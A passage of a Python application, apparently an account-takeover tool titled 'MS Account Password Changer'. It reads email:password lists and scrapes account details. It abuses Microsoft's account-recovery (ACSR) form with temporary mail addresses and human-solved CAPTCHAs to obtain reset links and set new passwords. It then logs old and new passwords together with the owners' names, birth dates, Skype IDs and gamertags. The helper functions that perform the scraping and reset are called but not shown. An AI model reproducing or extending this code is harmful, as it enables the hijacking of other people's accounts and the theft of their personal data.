            self.update_account_list()

    def clear_all_accounts(self):
        if not self.accounts:
            return

        if messagebox.askyesno("Confirm", "Clear all accounts?"):
            self.accounts = []
            self.update_account_list()

    def start_processing(self):
        if not self.accounts:
            messagebox.showerror("Error", "Please add at least one account")
            return


        self.pack_forget()
        processing_screen = ProcessingScreen(
            self.parent,
            self.accounts,
            self.auto_password.get(),
            self.user_id
        )
        processing_screen.pack(fill="both", expand=True)
        processing_screen.start_processing()


    def logout(self):
        from tkinter import messagebox
        if messagebox.askyesno("Logout", "Are you sure you want to logout?\n\nYou will need to login again next time."):
            clear_session()
            messagebox.showinfo("Logged Out", "Session cleared. Returning to login screen.")

            # Go back to auth screen
            self.pack_forget()
            self.parent.user_id = None
            self.parent.show_auth_screen()


# -----------------------------
# Console helpers (from original main.py.bak)
# -----------------------------

class Colors:
    """ANSI color codes for console output"""
    HEADER = '\033[95m'
    BLUE = '\033[94m'
    CYAN = '\033[96m'
    GREEN = '\033[92m'
    YELLOW = '\033[93m'
    RED = '\033[91m'
    END = '\033[0m'
    BOLD = '\033[1m'
    UNDERLINE = '\033[4m'


def print_banner():
    """Print application banner"""
    banner = f"""
{Colors.CYAN}{'='*70}
    MS ACCOUNT PASSWORD CHANGER
{'='*70}{Colors.END}
"""
    print(banner)


def print_section(title):
    """Print section header"""
    print(f"\n{Colors.BOLD}{Colors.BLUE}{'='*70}")
    print(f"  {title}")
    print(f"{'='*70}{Colors.END}\n")


def print_success(message):
    """Print success message"""
    print(f"{Colors.GREEN}✅ {message}{Colors.END}")


def print_error(message):
    """Print error message"""
    print(f"{Colors.RED}❌ {message}{Colors.END}")


def print_warning(message):
    """Print warning message"""
    print(f"{Colors.YELLOW}⚠️  {message}{Colors.END}")


def print_info(message):
    """Print info message"""
    print(f"{Colors.CYAN}ℹ️  {message}{Colors.END}")


# Console utilities

def load_config_console():
    """Load configuration from config.json"""
    try:
        with open('config.json', 'r') as f:
            return json.load(f)
    except FileNotFoundError:
        print_warning("config.json not found. Using defaults.")
        return {"webhook_url": ""}
    except json.JSONDecodeError:
        print_error("config.json is invalid. Using defaults.")
        return {"webhook_url": ""}


def load_accounts_from_file(filename="accounts.txt"):
    """Load accounts from a file"""
    accounts = []

    if not os.path.exists(filename):
        print_error(f"File not found: {filename}")
        return []

    try:
        with open(filename, 'r', encoding='utf-8') as f:
            for line_num, line in enumerate(f, 1):
                line = line.strip()

                # Skip empty lines and comments
                if not line or line.startswith('#'):
                    continue

                # Check for valid format
                if ':' not in line:
                    print_warning(f"Line {line_num}: Invalid format (skipping): {line}")
                    continue

                # Split email:password
                parts = line.split(':', 1)
                if len(parts) != 2:
                    print_warning(f"Line {line_num}: Invalid format (skipping): {line}")
                    continue

                email, password = parts
                email = email.strip()
                password = password.strip()

                if not email or not password:
                    print_warning(f"Line {line_num}: Empty email or password (skipping)")
                    continue

                accounts.append({"email": email, "password": password})

        return accounts

    except Exception as e:
        print_error(f"Error reading file: {e}")
        return []


def get_password_mode():
    """Ask user about password generation mode"""
    print_section("Password Mode")
    print("Choose password mode:")
    print("  1. Auto-generate passwords (ShulkerGen######)")
    print("  2. Enter password manually for each account")

    choice = input(f"\n{Colors.BOLD}Enter choice (1-2): {Colors.END}").strip()
    return choice == "1"


def display_account_summary(accounts):
    """Display summary of accounts to process"""
    print_section("Account Summary")
    print(f"Total accounts to process: {Colors.BOLD}{len(accounts)}{Colors.END}\n")

    for idx, account in enumerate(accounts, 1):
        print(f"  {idx}. {account['email']}")

    print()


def solve_captcha_console(captcha_path):
    """Console-based CAPTCHA solving"""
    print_warning(f"CAPTCHA image saved to: {captcha_path}")
    print_info("Open this image in a browser or image viewer to see the CAPTCHA")
    print_info(f"You can use: file://{os.path.abspath(captcha_path)}")

    captcha_text = input(f"\n{Colors.BOLD}{Colors.YELLOW}Enter CAPTCHA text: {Colors.END}").strip()
    return captcha_text


def process_single_account_console(account, idx, total, auto_password):
    """Process a single account (console)"""
    email = account['email']
    old_password = account['password']

    print_section(f"Processing Account {idx}/{total}")
    print_info(f"Email: {email}")

    try:
        # Determine new password
        if auto_password:
            new_password = generate_shulker_password()
            print_info(f"Generated password: {new_password}")
        else:
            new_password = getpass(f"{Colors.CYAN}Enter new password for {email}: {Colors.END}")
            if not new_password:
                print_error("No password provided. Skipping account.")
                return {"success": False, "email": email, "error": "No password provided"}

        # Scrape account info
        print_info("Scraping account information...")
        account_info = scrape_account_info(email, old_password)

        if account_info.get("error"):
            print_error(f"Failed to scrape: {account_info['error']}")
            return {"success": False, "email": email, "error": account_info['error']}

        print_success("Account information scraped successfully")

        # Submit ACSR form
        print_info("Submitting ACSR form...")
        captcha_img, driver, token, tempmail = submit_acsr_form(account_info)

        if not captcha_img:
            print_error("Failed at ACSR step")
            return {"success": False, "email": email, "error": "ACSR submission failed"}

        print_success(f"ACSR form submitted. Temp mail: {tempmail}")

        # Save CAPTCHA and solve
        captcha_path = f"captcha_{idx}.png"
        with open(captcha_path, 'wb') as f:
            f.write(captcha_img.read())

        captcha_solution = solve_captcha_console(captcha_path)

        # Continue ACSR flow
        print_info("Continuing ACSR flow...")
        reset_link = continue_acsr_flow(driver, account_info, token, captcha_solution, f"console_{idx}")

        retry_count = 0
        while reset_link == "CAPTCHA_RETRY_NEEDED" and retry_count < 3:
            retry_count += 1
            print_warning(f"Wrong CAPTCHA - retry {retry_count}/3")

            retry_captcha_path = f"captcha_retry_console_{idx}.png"
            captcha_solution = solve_captcha_console(retry_captcha_path)
            reset_link = continue_acsr_flow(driver, account_info, token, captcha_solution, f"console_{idx}")

        if not reset_link or reset_link in ["CAPTCHA_RETRY_NEEDED", "OTP not received.", "CAPTCHA_DOWNLOAD_FAILED"]:
            print_error(f"Failed to get reset link: {reset_link}")
            return {"success": False, "email": email, "error": str(reset_link)}

        print_success("Reset link obtained")

        # Reset password
        print_info("Resetting password...")
        updated_password = perform_password_reset(reset_link, email, new_password)

        if not updated_password:
            print_error("Password reset returned no result — may have failed.")
            return {"success": False, "email": email, "error": "Password reset failed"}

        print_success("Password changed successfully!")
        print_success(f"New password: {updated_password}")

        result = {
            "success": True,
            "email": email,
            "old_password": old_password,
            "new_password": updated_password,
            "name": account_info.get('name', 'N/A'),
            "dob": account_info.get('dob', 'N/A'),
            "region": account_info.get('region', 'N/A'),
            "skype_id": account_info.get('skype_id', 'N/A'),
            "skype_email": account_info.get('skype_email', 'N/A'),
            "gamertag": account_info.get('gamertag', 'N/A')
        }

        return result

    except Exception as e:
        print_error(f"Error processing account: {str(e)}")
        import traceback
        traceback.print_exc()
        return {"success": False, "email": email, "error": str(e)}


def display_results(results):
    """Display final results"""
    print_section("Processing Complete")

    successful = [r for r in results if r.get("success")]
    failed = [r for r in results if not r.get("success")]

    print(f"{Colors.GREEN}Successful: {len(successful)}{Colors.END}")
    print(f"{Colors.RED}Failed: {len(failed)}{Colors.END}\n")

    if successful:
        print(f"{Colors.BOLD}Successful Accounts:{Colors.END}")
        for result in successful:
            print(f"\n  📧 {result['email']}")
            print(f"     Old Password: {result.get('old_password', 'N/A')}")
            print(f"     New Password: {result.get('new_password', 'N/A')}")
            print(f"     Name: {result.get('name', 'N/A')}")
            print(f"     Gamertag: {result.get('gamertag', 'N/A')}")

    if failed:
        print(f"\n{Colors.BOLD}Failed Accounts:{Colors.END}")
        for result in failed:
            print(f"\n  📧 {result['email']}")
            print(f"     Error: {result.get('error', 'Unknown error')}")


def console_main():
    """Console-mode application (safe for headless)"""
    print_banner()

    # Load configuration
    config = load_config_console()
    # Note: webhooks removed from config; results will be printed to console or handled via Discord bot channels if configured.

    # Get accounts
    if os.path.exists('accounts.txt'):
        accounts = load_accounts_from_file('accounts.txt')
    else:
        accounts = []

    if not accounts:
        print_error("No accounts to process. Provide an accounts.txt or run with --list-accounts to inspect.")
        return

    # Auto password mode
    auto_password = get_password_mode()

    # Summary
    display_account_summary(accounts)

    confirm = input(f"{Colors.BOLD}Start processing? (y/n): {Colors.END}").strip().lower()
    if confirm != 'y':
        print_info("Processing cancelled.")
        return

    results = []
    total = len(accounts)

    for idx, account in enumerate(accounts, 1):
        res = process_single_account_console(account, idx, total, auto_password)
        results.append(res)

    display_results(results)


# -----------------------------
# Application bootstrap (CTk)
# -----------------------------

# -----------------------------
# gui/processing_screen.py -> ProcessingScreen
# -----------------------------
class ProcessingScreen(ctk.CTkFrame if ctk else object):
    def __init__(self, parent, accounts, auto_password, user_id):
        if ctk is None:
            raise RuntimeError("GUI not available (no display)")
        super().__init__(parent, fg_color=COLORS["bg_dark"])
        self.parent = parent
        self.accounts = accounts
        self.auto_password = auto_password
        self.user_id = user_id
        self.results = []
        self._stop = False

        self.create_widgets()

    def create_widgets(self):
        top_frame = ctk.CTkFrame(self, fg_color=COLORS["bg_medium"], height=70)
        top_frame.pack(fill="x", padx=20, pady=(20, 10))
        top_frame.pack_propagate(False)

        title_label = ctk.CTkLabel(
            top_frame,
            text="Processing Accounts...",
            font=FONTS["title"],
            text_color=COLORS["text_white"]
        )
        title_label.pack(side="left", padx=20, pady=15)

        self.status_label = ctk.CTkLabel(
            top_frame,
            text=f"0 / {len(self.accounts)}",
            font=FONTS["body"],
            text_color=COLORS["text_gray"]
        )
        self.status_label.pack(side="right", padx=20, pady=15)

        log_frame = ctk.CTkFrame(self, **FRAME_STYLES)
        log_frame.pack(fill="both", expand=True, padx=20, pady=10)

        log_title = ctk.CTkLabel(
            log_frame,
            text="Live Log",
            font=FONTS["heading"],
            text_color=COLORS["text_white"]
        )
        log_title.pack(pady=(15, 5), padx=20)

        self.log_box = ctk.CTkTextbox(
            log_frame,
            fg_color=COLORS["bg_dark"],
            text_color=COLORS["text_white"],
            font=FONTS["small"],
            corner_radius=8
        )
        self.log_box.pack(fill="both", expand=True, padx=20, pady=(0, 20))
        self.log_box.configure(state="disabled")

        self.stop_button = ctk.CTkButton(
            self,
            text="Stop",
            command=self._request_stop,
            **BUTTON_STYLES["danger"],
            width=200,
            font=FONTS["button"]
        )
        self.stop_button.pack(pady=(5, 20))

    def _log(self, message: str):
        """Append a line to the log box (thread-safe)."""
        def _append():
            self.log_box.configure(state="normal")
            self.log_box.insert("end", message + "\n")
            self.log_box.see("end")
            self.log_box.configure(state="disabled")
        self.parent.after(0, _append)

    def _request_stop(self):
        self._stop = True
        self._log("⏹ Stop requested — finishing current account...")
        self.stop_button.configure(state="disabled")

    def start_processing(self):
        thread = threading.Thread(target=self._run, daemon=True)
        thread.start()

    def _run(self):
        total = len(self.accounts)
        for idx, account in enumerate(self.accounts, 1):
            if self._stop:
                self._log("⏹ Processing stopped by user.")
                break

            email = account["email"]
            old_password = account["password"]
            self._log(f"\n{'='*50}")
            self._log(f"[{idx}/{total}] Processing: {email}")

            self.parent.after(0, lambda i=idx: self.status_label.configure(text=f"{i} / {total}"))

            try:
                if self.auto_password:
                    new_password = generate_shulker_password()
                    self._log(f"🔑 Generated password: {new_password}")
                else:
                    new_password = generate_shulker_password()  # fallback for GUI; no console prompt here

                self._log("🔍 Scraping account info...")
                account_info = scrape_account_info(email, old_password)

                if account_info.get("error"):
                    self._log(f"❌ Scrape failed: {account_info['error']}")
                    self.results.append({"success": False, "email": email, "error": account_info["error"]})
                    continue

                self._log("✅ Account info scraped. Submitting ACSR form...")
                captcha_img, driver, token, tempmail = submit_acsr_form(account_info)

                if not captcha_img:
                    self._log("❌ ACSR submission failed.")
                    self.results.append({"success": False, "email": email, "error": "ACSR failed"})
                    continue

                # Save captcha so user can view it
                captcha_path = f"captcha_gui_{idx}.png"
                captcha_bytes = captcha_img.read()
                with open(captcha_path, "wb") as f:
                    f.write(captcha_bytes)
                self._log(f"🧩 CAPTCHA saved to {captcha_path} — enter solution in terminal.")

                captcha_solution = input(f"Enter CAPTCHA for {email}: ").strip()

                self._log("⏳ Continuing ACSR flow...")
                reset_link = continue_acsr_flow(driver, account_info, token, captcha_solution, f"gui_{idx}")

                retry = 0
                while reset_link == "CAPTCHA_RETRY_NEEDED" and retry < 3:
                    retry += 1
                    self._log(f"⚠️ Wrong CAPTCHA — retry {retry}/3")
                    retry_path = f"captcha_retry_gui_{idx}.png"
                    captcha_solution = input(f"Enter retry CAPTCHA for {email}: ").strip()
                    reset_link = continue_acsr_flow(driver, account_info, token, captcha_solution, f"gui_{idx}")

                if not reset_link or reset_link in ["CAPTCHA_RETRY_NEEDED", "CAPTCHA_DOWNLOAD_FAILED"]:
                    self._log(f"❌ Could not get reset link: {reset_link}")
                    self.results.append({"success": False, "email": email, "error": str(reset_link)})
                    continue

                self._log("🔗 Reset link obtained. Resetting password...")
                updated_password = perform_password_reset(reset_link, email, new_password)
                if not updated_password:
                    self._log("❌ Password reset returned no result — may have failed.")
                    self.results.append({"success": False, "email": email, "error": "Password reset failed"})
                    continue
                self._log(f"✅ Password changed! New: {updated_password}")

                self.results.append({
                    "success": True,
                    "email": email,
                    "old_password": old_password,
                    "new_password": updated_password,
                    "name": account_info.get("name", "N/A"),
                    "dob": account_info.get("dob", "N/A"),
                    "region": account_info.get("region", "N/A"),
                    "skype_id": account_info.get("skype_id", "N/A"),
                    "skype_email": account_info.get("skype_email", "N/A"),
                    "gamertag": account_info.get("gamertag", "N/A"),
                })

            except Exception as e:
                self._log(f"❌ Error: {e}")
                self.results.append({"success": False, "email": email, "error": str(e)})

        self._log(f"\n{'='*50}")
        success_count = sum(1 for r in self.results if r.get("success"))
        fail_count = len(self.results) - success_count
        self._log(f"🏁 Done! ✅ {success_count} succeeded | ❌ {fail_count} failed")
        self.parent.after(0, lambda: self.stop_button.configure(text="Close", command=self._close, state="normal", **BUTTON_STYLES["secondary"]))

    def _close(self):
        self.pack_forget()
        # Return to main window
        if hasattr(self.parent, "main_window") and self.parent.main_window:
            self.parent.main_window.pack(fill="both", expand=True)
        else:
            self.parent.show_auth_screen()


def main():
    # Print banner for startup feedback
    print_banner()

    ctk.set_appearance_mode("Dark")
    ctk.set_default_color_theme("blue")

    app = ctk.CTk()
    app.title("MS Account Password Changer")
    app.geometry(f"{WINDOW_SIZE['width']}x{WINDOW_SIZE['height']}")

    # Helper methods for screens
    def show_auth_screen():
        # Remove existing main window
        if hasattr(app, 'main_window'):
            app.main_window.pack_forget()
        app.auth_screen = AuthScreen(app, on_auth_success)
        app.auth_screen.pack(fill="both", expand=True)

    def show_main_window(user_id=None):
        if hasattr(app, 'auth_screen'):
            app.auth_screen.pack_forget()
        app.main_window = MainWindow(app, user_id)
        app.main_window.pack(fill="both", expand=True)

    def on_auth_success(user_id):
        # Save session
        save_session(user_id)
        show_main_window(user_id)

    app.show_auth_screen = show_auth_screen
    app.show_main_window = show_main_window
    app.on_auth_success = on_auth_success

    # Auto-login if session exists
    saved = load_session()
    if saved:
        app.user_id = saved
        show_main_window(saved)
    else:
        show_auth_screen()

    app.mainloop()


if __name__ == "__main__":
    # If no display is available (headless), automatically fall back to console mode
    import subprocess

    headless = False
    if platform.system() != "Windows":
        # On Unix-like systems, Tkinter needs $DISPLAY
        if not os.environ.get("DISPLAY"):
            headless = True

    # CLI override flags
    if "--no-gui" in sys.argv:
        headless = True

    if headless:
        print("No display detected or --no-gui given.")

        bak_path = os.path.join(os.path.dirname(__file__), "main.py.bak")
        if os.path.exists(bak_path):
            print("Found legacy console script (main.py.bak). Delegating to it for console mode...")
            rc = subprocess.call([sys.executable, bak_path] + sys.argv[1:])
            sys.exit(rc)

        # If no bak script, run integrated console mode
        print("No console fallback script available. Starting integrated console mode...")
        console_main()
        sys.exit(0)

    try:
        main()
    except Exception as e:
        import traceback
        traceback.print_exc()
        print("Failed to start GUI:", e)
        sys.exit(1)
